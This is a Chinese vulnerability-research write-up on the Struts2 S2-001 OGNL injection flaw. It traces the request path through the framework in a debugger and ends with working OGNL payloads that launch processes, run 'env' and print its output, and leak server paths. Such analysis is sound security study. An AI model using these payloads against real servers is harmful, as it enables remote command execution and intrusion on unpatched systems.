---
title: "Struts2 s2-001漏洞"
slug: amrngsvfiegu1qmz
doc_id: 266031815
category: "漏洞研究"
path: "漏洞研究 / 框架 / Struck2系列"
created: 2026-04-16 05:23
updated: 2026-07-10 06:23
words: 10024
yuque: https://www.yuque.com/jiangyueshi-xoot8/eptvim/amrngsvfiegu1qmz
---
<font style="color:rgb(80, 80, 92);">Struts2是一个web应用程序框架，主要用于帮助开发者快速构建 Java Web 应用程序。</font>

<font style="color:rgb(80, 80, 92);">Struts2 对 OGNL 表达式的解析使用了开源组件 </font>`<font style="color:rgb(83, 83, 96);">opensymphony.xwork 2.0.3</font>`<font style="color:rgb(80, 80, 92);"> 所以会有漏洞</font>

<font style="color:rgb(80, 80, 92);"></font>

# <font style="color:rgb(80, 80, 92);">影响范围</font>
<font style="color:rgb(80, 80, 92);">WebWork 2.1 (with altSyntax enabled)</font>  
<font style="color:rgb(80, 80, 92);">WebWork 2.2.0 - WebWork 2.2.5</font>  
<font style="color:rgb(80, 80, 92);">Struts 2.0.0 - Struts 2.0.8</font>

<font style="color:rgb(80, 80, 92);"></font>

# <font style="color:rgb(80, 80, 92);">流程分析</font>
接下来我们以一个漏洞发现者的角度去看看是怎么走到OGNL表达式里面去的，又是如何处理的



在我们之前写的那个Demo中，我们的filter是在<font style="color:#080808;background-color:#ffffff;">org.apache.struts2.dispatcher.FilterDispatcher下的</font><font style="color:rgb(80, 80, 92);">在这一个类的</font><font style="color:rgb(80, 80, 92);"> </font>`<font style="color:rgb(83, 83, 96);">doFilter()</font>`<font style="color:rgb(80, 80, 92);"> </font><font style="color:rgb(80, 80, 92);">方法中做了下面这些业务：</font>

+ <font style="color:rgb(80, 80, 92);">设置编码和本地化信息</font>
+ <font style="color:rgb(80, 80, 92);">创建 ActionContext 对象</font>
+ <font style="color:rgb(80, 80, 92);">分配当前线程的分发器</font>
+ <font style="color:rgb(80, 80, 92);">将request对象进行封装</font>
+ <font style="color:rgb(80, 80, 92);">获取 ActionMapping 对象, ActionMapping 对象对应一个action详细配置信息</font>
+ <font style="color:rgb(80, 80, 92);">执行 Action 请求, 也就是第 172 行的 </font>`<font style="color:rgb(83, 83, 96);">serviceAction()</font>`<font style="color:rgb(80, 80, 92);"> 方法</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1776317254806-a242648a-350f-476a-a5b9-9a7eb92a4172.png)

正常运行demo

进入这个Filter的doFilter方法，下个断点，开始调试

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1776318781458-0d40cee6-3f8e-484c-88a9-b4480b2db040.png)

提交username和password

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1776318352420-f5592590-8238-45a7-a1f0-ce1bbfe706ce.png)

到达断点处，跟进serviceAction方法

<font style="color:rgb(80, 80, 92);">首先获取当前请求是否已经有 ValueStack 对象, 这样做的目的是在接受到 chain 跳转方式的请求时, 可以直接接管上次请求的 action。如果没有 ValueStack 对象，获取当前线程的ActionContext对象；如果有 ValueStack 对象，将事先处理好的请求中的参数 put 到 ValueStack 中，获取 ActionMapping 中配置的 namespace, name, method 值</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1776318944974-295580c1-d6ff-45cb-96d2-63ce4941654f.png)<font style="color:rgb(80, 80, 92);">通过 ActionProxyFactory 的 </font>`<font style="color:rgb(83, 83, 96);">createActionProxy()</font>`<font style="color:rgb(80, 80, 92);"> 类初始化一个 ActionProxy，在这过程中也会创建 </font>`<font style="color:rgb(83, 83, 96);">StrutsActionProxy</font>`<font style="color:rgb(80, 80, 92);"> 的实例，</font>`<font style="color:rgb(83, 83, 96);">StrutsActionProxy</font>`<font style="color:rgb(80, 80, 92);"> 是继承自</font>`<font style="color:rgb(83, 83, 96);">com.opensymphony.xwork2.DefaultActionProxy</font>`<font style="color:rgb(80, 80, 92);"> 的, 在这个代理对象内部实际上就持有了</font>`<font style="color:rgb(83, 83, 96);">DefaultActionInvocation</font>`<font style="color:rgb(80, 80, 92);"> 的一个实例。</font>![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1776319037293-78c62699-0fe4-44fe-b740-454c6df74b89.png)

<font style="color:rgb(80, 80, 92);">DefaultActionInvocation 对象中保存了 Action 调用过程中需要的一切信息</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1776319132805-430347af-b35c-488e-80a6-fd9047ffa5aa.png)

继续往下走，跟进proxy.execute()

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1776319173228-ea17e744-f108-4730-8d02-c84fae757b4f.png)<font style="color:rgb(80, 80, 92);">获取到了上下文环境，并调用 setter 方式赋值上下文，接着继续跟进 </font>`<font style="color:rgb(83, 83, 96);">invoke()</font>`<font style="color:rgb(80, 80, 92);"> 方法。</font>  
![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1776319221631-7a47059e-49f7-453f-a0e8-fc6cf22ff588.png)<font style="color:rgb(80, 80, 92);">在 </font>`<font style="color:rgb(83, 83, 96);">invoke()</font>`<font style="color:rgb(80, 80, 92);"> 方法中，首先会顺序的递归执行当前 Action 中所配置的所有的拦截器, </font>**<font style="color:rgb(80, 80, 92);">直到拦截器遍历完毕调用真正的 Action</font>**<font style="color:rgb(80, 80, 92);">，此处是一个 </font>`<font style="color:rgb(83, 83, 96);">interceptor</font>`<font style="color:rgb(80, 80, 92);"> 迭代器在进行遍历操作，对应遍历的内容是 struts2 包内的 struts-default.xml 里面的 </font>`<font style="color:rgb(83, 83, 96);">interceptors</font>`<font style="color:rgb(80, 80, 92);"> 标签中的内容</font>![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1776319319071-8f638daf-086d-4ce4-ac4b-8563fc24bb74.png)<font style="color:rgb(80, 80, 92);">在众多迭代器里面，</font>`<font style="color:rgb(83, 83, 96);">param</font>`<font style="color:rgb(80, 80, 92);"> 这一个迭代器是用来处理我们输入的参数的，所以想到，会不会这个迭代器里就有所谓的 OGNL 表达式的处理捏？从漏洞发现者的角度思考，一定是这样的，因为本质上来说，就是要去找 Struts2 的哪个地方调用了 OGNL 表达式，这里被找到之后，关于 S2 系列的漏洞才是开始一石激起千层浪。</font>

进入到这个类中，<font style="color:rgb(80, 80, 92);">它表明了这个类能够处理 OGNL 表达式，并且已经考虑了安全性问题，不过似乎考虑的并不到位。</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1776319484218-f6a9eee1-edc5-4abe-877b-d3f8de6db651.png)

继续往下走，直到第三次迭代

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1776319902211-d19ad51d-02de-4cbf-8e28-4e908c8fdd67.png)

在这个类中进行了对应的迭代器判断![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1776319951030-904541a1-36fb-4b9c-adab-49189c01712e.png)

一路F9，直到迭代器是pasrams为止

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1776320034786-1a30b950-9a58-4be3-8b0c-ff4dc3df6232.png)<font style="color:rgb(80, 80, 92);">跟进。跟进之后会到 </font>`<font style="color:rgb(83, 83, 96);">ParametersInterceptor.doIntercept()</font>`<font style="color:rgb(80, 80, 92);"> 方法处</font>![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1776320060003-16f05dcf-04d4-4d4e-bff0-1057f562b90e.png)![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1776320114554-6ce094a2-462a-4d94-8161-b678fdaeedc5.png)<font style="color:rgb(80, 80, 92);">跟进到 </font>`<font style="color:rgb(83, 83, 96);">setParameters()</font>`<font style="color:rgb(80, 80, 92);"> 方法里面，再从这里面跟进 </font>`<font style="color:rgb(83, 83, 96);">setValue()</font>`<font style="color:rgb(80, 80, 92);"> 方法，为什么要跟进 </font>`<font style="color:rgb(83, 83, 96);">setValue()</font>`<font style="color:rgb(80, 80, 92);"> 方法呢？其实是根据它的注释来的，因为 OGNL 的语句会被送到 </font>`<font style="color:rgb(83, 83, 96);">OgnlValueStack#setValue</font>`<font style="color:rgb(80, 80, 92);"> 处进行处理。</font>![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1776320170826-af08d5d9-4523-4900-b9ec-041bdbc48d97.png)![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1776320182817-a7137ea7-920e-4a44-9cf1-9471de41d4a8.png)![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1776320200522-718e1dad-bda1-4488-8a32-c3b1824d0ea9.png)

继续跟进

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1776320273123-db6e28ab-39ef-4531-9b6c-47979f30e79d.png)![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1776320284973-9842481e-88e9-4a1b-8d55-8bbb58b70d15.png)![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1776320298465-f30d1bb4-f7c9-4d84-bfb5-1c206e67cbb0.png)![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1776320329726-fd642e1d-6cdb-4891-a8de-b290feae9f2a.png)

<font style="color:rgb(80, 80, 92);">一路F8</font>

<font style="color:rgb(80, 80, 92);">在经历过一系列迭代器之后，所以迭代器都处理完毕了，执行了 </font>`<font style="color:rgb(83, 83, 96);">invokeActionOnly()</font>`<font style="color:rgb(80, 80, 92);"> 方法</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1776320496456-b7a2e064-e389-48d9-a922-4b3871a5e5aa.png)

<font style="color:rgb(80, 80, 92);">通过反射调用执行了 action 实现类里的 execute 方法，开始处理用户的逻辑信息</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1776320532492-2d5db5a9-4b76-4bfb-ba0f-6feb8a689aff.png)<font style="color:rgb(80, 80, 92);">处理完毕用户的逻辑信息之后，我们继续往下走，跟进</font><font style="color:rgb(80, 80, 92);"> </font>`<font style="color:rgb(83, 83, 96);">executeResult()</font>`

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1776320614778-d342700a-c54f-4881-92d4-c87acfd94b9e.png)

首先通过createResult方法获取一个result对象

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1776320905840-b34b238d-bc87-4c35-887d-f0d5ff80e463.png)<font style="color:rgb(80, 80, 92);">继续往下走，</font>`<font style="color:rgb(83, 83, 96);">executeResult()</font>`<font style="color:rgb(80, 80, 92);"> </font><font style="color:rgb(80, 80, 92);">方法中调用了</font><font style="color:rgb(80, 80, 92);"> </font>`<font style="color:rgb(83, 83, 96);">execute()</font>`<font style="color:rgb(80, 80, 92);"> </font><font style="color:rgb(80, 80, 92);">方法；跟进</font><font style="color:rgb(80, 80, 92);"> </font>`<font style="color:rgb(83, 83, 96);">doExecute()</font>`

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1776320936124-e97b35fb-629e-4a52-82c0-fced972a49ec.png)

<font style="color:rgb(80, 80, 92);">准备执行环境: request, pageContext 等等后，发送真正的响应信息，可以看到我们自己配置时候返回结果是 </font>`<font style="color:rgb(83, 83, 96);">jsp</font>`<font style="color:rgb(80, 80, 92);"> 文件</font>![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1776321000774-a82ee9fb-4c69-4e24-814a-04e625966734.png)

<font style="color:rgb(80, 80, 92);">之后调用</font>`<font style="color:rgb(83, 83, 96);">JspServlet</font>`<font style="color:rgb(80, 80, 92);">来处理请求，在解析标签的时候，在标签的开始和结束位置，会分别调用对应实现类如</font>`<font style="color:rgb(83, 83, 96);">org.apache.struts2.views.jsp.ComponentTagSupport</font>`<font style="color:rgb(80, 80, 92);"> 中的 </font>`<font style="color:rgb(83, 83, 96);">doStartTag()</font>`<font style="color:rgb(80, 80, 92);">（一些初始化操作) 及 </font>`<font style="color:rgb(83, 83, 96);">doEndTag()</font>`<font style="color:rgb(80, 80, 92);"> （标签解析后调用end方法)方法，这下终于到了我们漏洞触发的地方，这里会调用组件 </font>`<font style="color:rgb(83, 83, 96);">org.apache.struts2.components.UIBean</font>`<font style="color:rgb(80, 80, 92);"> 的</font>`<font style="color:rgb(83, 83, 96);">end()</font>`<font style="color:rgb(80, 80, 92);"> 方法</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1776321272075-90fe2d03-e686-4013-b102-227d06300724.png)![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1776321302018-0c0cf8d4-d212-4b1e-9a1e-a453d71fdb07.png)



后续调试不会跟进了，大概逻辑就是后续会解析username处的OGNL表示，从而达到RCE



# 漏洞利用
```java
%{(new java.lang.ProcessBuilder(new java.lang.String[]{"calc"})).start()}
```

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1776321813462-8502a633-e660-430f-8530-4c9e3b2e0838.png)



## 利用payload
**获取tomcat路劲**

```java
%{"tomcatBinDir{"+@java.lang.System@getProperty("user.dir")+"}"}
```

**获取web路径**

```java
%{#req=@org.apache.struts2.ServletActionContext@getRequest(),#response=#context.get("com.opensymphony.xwork2.dispatcher.HttpServletResponse").getWriter(),#response.println(#req.getRealPath('/')),#response.flush(),#response.close()}
```

**命令执行**

```java
%{#a=(new java.lang.ProcessBuilder(new java.lang.String[]{"env"})).redirectErrorStream(true).start(),#b=#a.getInputStream(),#c=new java.io.InputStreamReader(#b),#d=new java.io.BufferedReader(#c),#e=new char[50000],#d.read(#e),#f=#context.get("com.opensymphony.xwork2.dispatcher.HttpServletResponse"),#f.getWriter().println(new java.lang.String(#e)),#f.getWriter().flush(),#f.getWriter().close()}
```
